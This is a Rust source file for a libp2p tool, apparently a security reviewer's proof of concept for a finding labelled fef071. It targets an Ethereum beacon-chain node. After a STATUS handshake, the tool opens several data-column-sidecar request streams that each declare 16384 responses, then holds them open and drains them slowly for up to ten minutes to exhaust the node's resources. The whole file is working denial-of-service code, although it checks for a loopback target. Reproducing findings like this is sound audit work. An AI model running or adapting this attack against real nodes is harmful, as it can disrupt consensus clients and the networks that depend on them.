use fef071_reviewer_attacker::{
    data_columns_by_range_rpc_request, data_columns_by_root_rpc_request, fork_digest_from_topic, invalid_input,
    metadata_v3_rpc_response, parse_root, ping_v1_rpc_response, status_v2_rpc_request,
    status_v2_rpc_response, validate_loopback_target,
};
use futures::{AsyncReadExt, AsyncWriteExt, StreamExt, channel::mpsc};
use libp2p::{
    Multiaddr, StreamProtocol, SwarmBuilder,
    gossipsub::{self, IdentTopic, MessageAuthenticity},
    identify,
    multiaddr::Protocol,
    noise,
    swarm::{NetworkBehaviour, SwarmEvent},
    tcp, yamux,
};
use libp2p_stream as stream;
use std::{error::Error, io, time::Duration};

const USAGE: &str = "usage: fef071-reviewer-attacker <loopback-multiaddr> <beacon-topic> <head-root> <head-slot> <finalized-root> <finalized-epoch> <data-root> <column-index> <fixture-slot> <hold-seconds>";
const STATUS_V2_PROTOCOL: StreamProtocol =
    StreamProtocol::new("/eth2/beacon_chain/req/status/2/ssz_snappy");
const PING_V1_PROTOCOL: StreamProtocol =
    StreamProtocol::new("/eth2/beacon_chain/req/ping/1/ssz_snappy");
const METADATA_V3_PROTOCOL: StreamProtocol =
    StreamProtocol::new("/eth2/beacon_chain/req/metadata/3/ssz_snappy");
const DATA_COLUMNS_BY_ROOT_V1_PROTOCOL: StreamProtocol =
    StreamProtocol::new("/eth2/beacon_chain/req/data_column_sidecars_by_root/1/ssz_snappy");
const DATA_COLUMNS_BY_RANGE_V1_PROTOCOL: StreamProtocol =
    StreamProtocol::new("/eth2/beacon_chain/req/data_column_sidecars_by_range/1/ssz_snappy");
const MAX_INBOUND_STREAMS: usize = 16;

#[derive(NetworkBehaviour)]
struct AttackBehaviour {
    gossipsub: gossipsub::Behaviour,
    identify: identify::Behaviour,
    stream: stream::Behaviour,
}

async fn send_status_v2(
    mut control: stream::Control,
    peer: libp2p::PeerId,
    request: Vec<u8>,
) -> Result<(), String> {
    let mut rpc_stream = control
        .open_stream(peer, STATUS_V2_PROTOCOL)
        .await
        .map_err(|error| format!("open status-v2 stream: {error}"))?;
    rpc_stream
        .write_all(&request)
        .await
        .map_err(|error| format!("write status-v2 request: {error}"))?;
    rpc_stream
        .flush()
        .await
        .map_err(|error| format!("flush status-v2 request: {error}"))?;
    let mut response = vec![];
    rpc_stream
        .read_to_end(&mut response)
        .await
        .map_err(|error| format!("read status-v2 response: {error}"))?;
    match response.first() {
        Some(0) => Ok(()),
        Some(code) => Err(format!("status-v2 response code was {code}")),
        None => Err("status-v2 response was empty".into()),
    }
}

async fn serve_request_response(
    mut incoming: stream::IncomingStreams,
    response: Vec<u8>,
    protocol: &'static str,
    read_request: bool,
) {
    let mut served = 0usize;
    while let Some((peer_id, mut rpc_stream)) = incoming.next().await {
        if served >= MAX_INBOUND_STREAMS {
            eprintln!("dropping excess inbound {protocol} stream peer={peer_id}");
            continue;
        }
        served += 1;
        let response = response.clone();
        tokio::spawn(async move {
            if read_request {
                let mut request = vec![];
                match tokio::time::timeout(
                    Duration::from_secs(5),
                    rpc_stream.read_to_end(&mut request),
                )
                .await
                {
                    Ok(Ok(_)) => {}
                    Ok(Err(error)) => {
                        eprintln!("failed reading inbound {protocol} peer={peer_id}: {error}");
                        return;
                    }
                    Err(_) => {
                        eprintln!("timed out reading inbound {protocol} peer={peer_id}");
                        return;
                    }
                }
            }
            if let Err(error) = rpc_stream.write_all(&response).await {
                eprintln!("failed writing inbound {protocol} peer={peer_id}: {error}");
                return;
            }
            if let Err(error) = rpc_stream.close().await {
                eprintln!("failed closing inbound {protocol} peer={peer_id}: {error}");
            }
        });
    }
}

fn spawn_slow_reader<S>(
    request_index: usize,
    protocol: StreamProtocol,
    mut rpc_stream: S,
    hold_seconds: u64,
    slow_read_interval_ms: u64,
    slow_read_bytes: usize,
) -> tokio::task::JoinHandle<()>
where
    S: futures::AsyncRead + Unpin + Send + 'static,
{
    tokio::spawn(async move {
        let deadline = tokio::time::Instant::now() + Duration::from_secs(hold_seconds);
        let interval = Duration::from_millis(slow_read_interval_ms);
        let mut total_read = 0usize;
        let mut cycle = 0usize;
        let mut buffer = vec![0u8; slow_read_bytes.min(64 * 1024)];
        loop {
            tokio::time::sleep(interval).await;
            if tokio::time::Instant::now() >= deadline {
                break;
            }
            cycle += 1;
            let mut cycle_read = 0usize;
            let cycle_deadline = tokio::time::Instant::now() + Duration::from_secs(2);
            while cycle_read < slow_read_bytes && tokio::time::Instant::now() < cycle_deadline {
                let remaining = slow_read_bytes - cycle_read;
                let read_len = remaining.min(buffer.len());
                match tokio::time::timeout(
                    Duration::from_millis(250),
                    rpc_stream.read(&mut buffer[..read_len]),
                )
                .await
                {
                    Ok(Ok(0)) => {
                        eprintln!("slow_read_closed=true request_index={request_index} protocol={protocol} cycle={cycle} total_read={total_read}");
                        return;
                    }
                    Ok(Ok(read)) => {
                        cycle_read += read;
                        total_read += read;
                    }
                    Ok(Err(error)) => {
                        eprintln!("slow_read_error=true request_index={request_index} protocol={protocol} cycle={cycle} total_read={total_read} error={error}");
                        return;
                    }
                    Err(_) => break,
                }
            }
            eprintln!("slow_read_cycle=true request_index={request_index} protocol={protocol} cycle={cycle} cycle_read={cycle_read} total_read={total_read}");
        }
    })
}

async fn send_requests_and_hold(
    mut control: stream::Control,
    peer: libp2p::PeerId,
    root_request: Vec<u8>,
    range_request: Vec<u8>,
    profile: &str,
    hold_seconds: u64,
    slow_read_interval_ms: u64,
    slow_read_bytes: usize,
    second_pair_delay_ms: u64,
) -> Result<(), String> {
    let protocols = match profile {
        "mixed4" => vec![
            DATA_COLUMNS_BY_ROOT_V1_PROTOCOL,
            DATA_COLUMNS_BY_RANGE_V1_PROTOCOL,
            DATA_COLUMNS_BY_ROOT_V1_PROTOCOL,
            DATA_COLUMNS_BY_RANGE_V1_PROTOCOL,
        ],
        "root4" => vec![DATA_COLUMNS_BY_ROOT_V1_PROTOCOL; 4],
        _ => return Err(format!("unknown request profile: {profile}")),
    };
    let mut held_streams = Vec::with_capacity(protocols.len());
    let mut early_drain_tasks = Vec::new();
    let first_send_time = tokio::time::Instant::now();
    for (index, protocol) in protocols.into_iter().enumerate() {
        if index == 2 && second_pair_delay_ms > 0 {
            tokio::time::sleep_until(
                first_send_time + Duration::from_millis(second_pair_delay_ms),
            )
            .await;
        }
        let request = if protocol == DATA_COLUMNS_BY_ROOT_V1_PROTOCOL {
            &root_request
        } else {
            &range_request
        };
        let mut rpc_stream = control
            .open_stream(peer, protocol.clone())
            .await
            .map_err(|error| format!("open request {index} ({protocol}): {error}"))?;
        rpc_stream
            .write_all(request)
            .await
            .map_err(|error| format!("write request {index} ({protocol}): {error}"))?;
        rpc_stream
            .flush()
            .await
            .map_err(|error| format!("flush request {index} ({protocol}): {error}"))?;
        eprintln!("request_sent=true request_index={index} protocol={protocol} rpc_bytes={} declared_responses=16384", request.len());
        if second_pair_delay_ms > 0 && slow_read_interval_ms > 0 && slow_read_bytes > 0 {
            early_drain_tasks.push(spawn_slow_reader(
                index + 1,
                protocol,
                rpc_stream,
                hold_seconds,
                slow_read_interval_ms,
                slow_read_bytes,
            ));
        } else {
            held_streams.push((index + 1, protocol, rpc_stream));
        }
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    if slow_read_interval_ms > 0 && slow_read_bytes > 0 {
        let mut drain_tasks = early_drain_tasks;
        for (request_index, protocol, rpc_stream) in held_streams {
            drain_tasks.push(spawn_slow_reader(
                request_index,
                protocol,
                rpc_stream,
                hold_seconds,
                slow_read_interval_ms,
                slow_read_bytes,
            ));
        }
        tokio::time::sleep(Duration::from_secs(hold_seconds)).await;
        for task in drain_tasks {
            task.abort();
        }
        return Ok(());
    }
    tokio::time::sleep(Duration::from_secs(hold_seconds)).await;
    let _held_streams = held_streams;
    Ok(())
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn Error>> {
    let args = std::env::args().skip(1).collect::<Vec<_>>();
    if args.len() != 10 {
        eprintln!("{USAGE}");
        std::process::exit(2);
    }

    validate_loopback_target(&args[0])?;
    let target: Multiaddr = args[0].parse()?;
    let target_peer = target
        .iter()
        .find_map(|protocol| match protocol {
            Protocol::P2p(peer_id) => Some(peer_id),
            _ => None,
        })
        .ok_or_else(|| invalid_input("target must include /p2p/<peer-id>"))?;
    let topic = IdentTopic::new(args[1].clone());
    let fork_digest = fork_digest_from_topic(&args[1])?;
    let head_root = parse_root(&args[2])?;
    let head_slot = args[3].parse::<u64>()?;
    let finalized_root = parse_root(&args[4])?;
    let finalized_epoch = args[5].parse::<u64>()?;
    let data_root = parse_root(&args[6])?;
    let column_index = args[7].parse::<u64>()?;
    let fixture_slot = args[8].parse::<u64>()?;
    let hold_seconds = args[9].parse::<u64>()?;
    let profile = std::env::var("FEF071_REQUEST_PROFILE").unwrap_or_else(|_| "mixed4".into());
    let slow_read_interval_ms = std::env::var("FEF071_SLOW_READ_INTERVAL_MS")
        .unwrap_or_else(|_| "0".to_owned())
        .parse::<u64>()?;
    let slow_read_bytes = std::env::var("FEF071_SLOW_READ_BYTES")
        .unwrap_or_else(|_| "0".to_owned())
        .parse::<usize>()?;
    let second_pair_delay_ms = std::env::var("FEF071_SECOND_PAIR_DELAY_MS")
        .unwrap_or_else(|_| "0".to_owned())
        .parse::<u64>()?;
    if hold_seconds == 0 || hold_seconds > 600 {
        return Err(invalid_input("hold-seconds must be in 1..=600").into());
    }
    if slow_read_interval_ms > 30_000 || slow_read_bytes > 4 * 1024 * 1024 {
        return Err(invalid_input(
            "slow-read interval must be <=30000 ms and bytes must be <=4194304",
        )
        .into());
    }
    if second_pair_delay_ms > 20_000 {
        return Err(invalid_input("second-pair delay must be <=20000 ms").into());
    }

    let config = gossipsub::ConfigBuilder::default()
        .heartbeat_interval(Duration::from_millis(700))
        .validation_mode(gossipsub::ValidationMode::Anonymous)
        .max_transmit_size(10 * 1024 * 1024)
        .build()
        .map_err(|error| invalid_input(error.to_string()))?;
    let mut gossipsub =
        gossipsub::Behaviour::new(MessageAuthenticity::Anonymous, config).map_err(invalid_input)?;
    gossipsub.subscribe(&topic)?;
    gossipsub.add_explicit_peer(&target_peer);

    let stream = stream::Behaviour::new();
    let mut control = stream.new_control();
    let ping_streams = control.accept(PING_V1_PROTOCOL)?;
    let metadata_streams = control.accept(METADATA_V3_PROTOCOL)?;
    let status_streams = control.accept(STATUS_V2_PROTOCOL)?;
    let status_request = status_v2_rpc_request(
        fork_digest,
        finalized_root,
        finalized_epoch,
        head_root,
        head_slot,
    )?;
    tokio::spawn(serve_request_response(
        ping_streams,
        ping_v1_rpc_response(0)?,
        "ping-v1",
        true,
    ));
    tokio::spawn(serve_request_response(
        metadata_streams,
        metadata_v3_rpc_response(0, 4)?,
        "metadata-v3",
        false,
    ));
    tokio::spawn(serve_request_response(
        status_streams,
        status_v2_rpc_response(
            fork_digest,
            finalized_root,
            finalized_epoch,
            head_root,
            head_slot,
        )?,
        "status-v2",
        true,
    ));

    let local_key = libp2p::identity::Keypair::generate_secp256k1();
    let mut swarm = SwarmBuilder::with_existing_identity(local_key)
        .with_tokio()
        .with_tcp(
            tcp::Config::default(),
            noise::Config::new,
            yamux::Config::default,
        )?
        .with_behaviour(|key| AttackBehaviour {
            gossipsub,
            identify: identify::Behaviour::new(
                identify::Config::new("eth2/1.0.0".into(), key.public())
                    .with_agent_version("fef071-reviewer-attacker/0.1.0".into()),
            ),
            stream,
        })?
        .build();
    let local_peer = *swarm.local_peer_id();
    swarm.dial(target)?;
    eprintln!("dialing target={target_peer} local_peer={local_peer}");

    let deadline = tokio::time::Instant::now() + Duration::from_secs(60);
    let (status_sender, mut status_receiver) = mpsc::unbounded();
    let mut status_started = false;
    let mut status_complete = false;
    let mut target_connected = false;
    while !(status_complete && target_connected) {
        let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
        if remaining.is_zero() {
            return Err(
                io::Error::new(io::ErrorKind::TimedOut, "STATUS handshake timed out").into(),
            );
        }
        tokio::select! {
            status = status_receiver.next(), if !status_complete => {
                match status {
                    Some(Ok(())) => {
                        status_complete = true;
                        eprintln!("status_v2=true");
                    }
                    Some(Err(error)) => return Err(io::Error::other(error).into()),
                    None => return Err(io::Error::other("STATUS task ended without a result").into()),
                }
            }
            event = tokio::time::timeout(remaining, swarm.select_next_some()) => {
                match event? {
                    SwarmEvent::ConnectionEstablished { peer_id, .. } if peer_id == target_peer => {
                        target_connected = true;
                        if !status_started {
                            status_started = true;
                            let sender = status_sender.clone();
                            let status_control = control.clone();
                            let request = status_request.clone();
                            tokio::spawn(async move {
                                let _ = sender.unbounded_send(send_status_v2(status_control, peer_id, request).await);
                            });
                        }
                    }
                    SwarmEvent::Behaviour(AttackBehaviourEvent::Identify(identify::Event::Received { peer_id, info, .. })) => {
                        eprintln!("identify peer={peer_id} agent={} protocol={}", info.agent_version, info.protocol_version);
                    }
                    SwarmEvent::ConnectionClosed { peer_id, cause, .. } if peer_id == target_peer => {
                        return Err(io::Error::new(io::ErrorKind::ConnectionAborted, format!("target closed during handshake: {cause:?}")).into());
                    }
                    SwarmEvent::OutgoingConnectionError { error, .. } => {
                        return Err(io::Error::other(format!("outgoing connection failed: {error}")).into());
                    }
                    _ => {}
                }
            }
        }
    }

    let root_request = data_columns_by_root_rpc_request(data_root, column_index)?;
    let range_request = data_columns_by_range_rpc_request(fixture_slot, column_index)?;
    let attack = send_requests_and_hold(
        control,
        target_peer,
        root_request,
        range_request,
        &profile,
        hold_seconds,
        slow_read_interval_ms,
        slow_read_bytes,
        second_pair_delay_ms,
    );
    tokio::pin!(attack);
    let mut target_closed = false;
    loop {
        tokio::select! {
            result = &mut attack => {
                result.map_err(io::Error::other)?;
                break;
            }
            event = swarm.select_next_some() => {
                match event {
                    SwarmEvent::ConnectionClosed { peer_id, cause, .. } if peer_id == target_peer => {
                        eprintln!("target_closed=true cause={cause:?}");
                        target_closed = true;
                        break;
                    }
                    SwarmEvent::OutgoingConnectionError { error, .. } => {
                        return Err(io::Error::other(format!("outgoing connection failed during request: {error}")).into());
                    }
                    _ => {}
                }
            }
        }
    }
    println!(
        "attack_complete=true profile={profile} column_index={column_index} target_closed={target_closed} local_peer={local_peer}"
    );
    Ok(())
}
